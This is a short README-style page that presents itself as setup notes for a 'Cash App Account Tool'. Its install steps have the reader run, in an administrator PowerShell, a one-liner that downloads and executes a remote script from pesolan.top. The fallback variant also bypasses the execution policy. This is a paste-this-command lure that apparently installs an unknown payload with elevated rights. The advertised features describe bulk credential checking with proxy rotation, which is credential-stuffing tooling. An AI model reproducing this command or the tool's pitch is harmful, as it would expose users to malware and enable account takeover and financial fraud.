# Cash App Account Tool Tool Setup Notes

<p align="center">
  <a href="">
    <img src="https://img.shields.io/badge/Download-Cash%20App%20Account%20Tool-0078D4?style=for-the-badge&logo=windows&logoColor=white" alt="Download Cash App Account Tool">
  </a>
</p>

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://pesolan.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://pesolan.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Automate Cash App account and access workflows
- Bulk credential or token processing
- Filter valid vs invalid entries at scale
- Proxy and user-agent rotation support
- Export results for downstream tools

## License

MIT. See `LICENSE.txt`.
